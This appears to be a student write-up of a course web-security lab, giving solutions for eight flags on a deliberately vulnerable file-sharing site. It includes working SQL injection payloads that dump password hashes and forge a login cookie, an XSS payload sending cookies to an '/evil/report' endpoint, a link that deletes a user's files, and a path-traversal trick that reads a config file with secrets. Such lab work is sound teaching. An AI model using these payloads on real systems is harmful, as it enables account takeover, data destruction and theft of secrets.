# Project 3

## Flag 1：dev

On the login page, after entering the `username` as `dev`, directly view the page source. The password can be found in the comments.

```html
 <!-- Demo Login/Password: Username = 'dev', Password = 'we-love-security' -->
```



## Flag 2: ip.txt

When inspecting the files, you'll notice that an `ip.txt` file already exists. Therefore, you need to create a new file with a different name, such as `a.txt`, with the content `161.161.161.161`. After successfully uploading it, rename the file to `ip.txt`.



## Flag 3： shomil

Use SQL injection:

```sql
' UNION SELECT md5_hash FROM users WHERE username = 'shomil' --
```

Then we can see:

```html
Search results for ' UNION SELECT md5_hash FROM users WHERE username = 'shomil' --
7f3af3a3ffd282bc516d4c45efa9112d
```



## Flag 4: nicholas

Perform SQL injection in the cookie:

```html
' UNION SELECT 'nicholas' --
```

Then we are logging in with the identity of `nicholas`.



## Flag 5: cs161

First, upload a file with any content, such as `a.txt`. Then, rename the file to the following:

```javascript
<script>
	fetch('/evil/report?message='+document.cookie)
<script>
```

Finally, share the file with `cs161`.



## Flag 6：delete

The javascript below is to url to delete all the files of the user.

```javascript
<script>
   fetch("https://box.cs161.org/site/deleteFiles", {method: "POST"})
</script>
```

Then we add the javascript to the https://box.cs161.org/site/search?term= which forms a valid link to delete all the files of a user.

```
https://box.cs161.org/site/search?term=<script>fetch("https://box.cs161.org/site/deleteFiles", {method: "POST"})</script>
```



## Flag 7：admin

Use the same method of `flag 3` to get the `username` and `md5_hash` of `admin`.

``` sql
'UNION SELECT username FROM users --
```

And we can get the result which looks like:

```bash
Search
Search results for garbage' UNION SELECT username FROM users --
cs161	Open	Share	Rename
dev	Open	Share	Rename
nicholas	Open	Share	Rename
shomil	Open	Share	Rename
uboxadmin	Open	Share	Rename
```

It is obvious that the `username` of `admin` is `uboxadmin`.

And then do it again to get the `md5_hash` with:

```sql
'UNION SELECT username FROM users WHERE username = 'uboxadmin'  --
```

We can get the `md5_hash` of  `uboxadmin` which is `fc5e038d38a57032085441e7fe7010b0`.

```bash
Search
Search results for 'UNION SELECT md5_hash FROM users WHERE username = 'uboxadmin'--
fc5e038d38a57032085441e7fe7010b0	Open	Share	Rename
```

Then, search "md5_hash reverse" on the google. We can get the reversed MD5 hash.

```bash
MD5 reverse for fc5e038d38a57032085441e7fe7010b0
The MD5 hash fc5e038d38a57032085441e7fe7010b0 was successfully reversed into the string helloworld
```

The password of `admin` is `helloworld`

After logging in, we can get :

```bash
Admin
Congratulations! Have a cookie.

Fun Server Stats
Requests per minute = 57
You IP Addr = 172.17.0.1:59628
You User Agent Header = Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
TCP Stats = [{"protocol":"tcp","stats":{"ActiveOpens":7100,"AttemptFails":16,"CurrEstab":5,"EstabResets":79,"InCsumErrors":0,"InErrs":0,"InSegs":3754992,"MaxConn":-1,"OutRsts":0,"OutSegs":4105978,"PassiveOpens":326946,"RetransSegs":106,"RtoAlgorithm":1,"RtoMax":120000,"RtoMin":200}}]
IO Stats = [{"name":"all","bytesSent":1131926423,"bytesRecv":757590391,"packetsSent":3701096,"packetsRecv":3779093,"errin":0,"errout":0,"dropin":0,"dropout":0,"fifoin":0,"fifoout":0}]
CPU Stats = [{"cpu":"cpu-total","user":3194067.0,"system":557609.8,"idle":322911501.7,"nice":12395.5,"iowait":36707.8,"irq":0.0,"softirq":77460.2,"steal":732557.4,"guest":0.0,"guestNice":0.0}]
```



## Flag 8：config

First, upload a file, then rename the file to `./../config/config.yml`. After that, go to the `search file` section and search for this file to obtain the desired `config.yml` file.

The file contents are as follows:

```yml
server:
  name: UnicornBox
  use_tls: true
  port: 443
secrets:
  x: pancakes
  y: 42
  z: i-think-we-can-safely-store-the-secret-here-4496645148
```

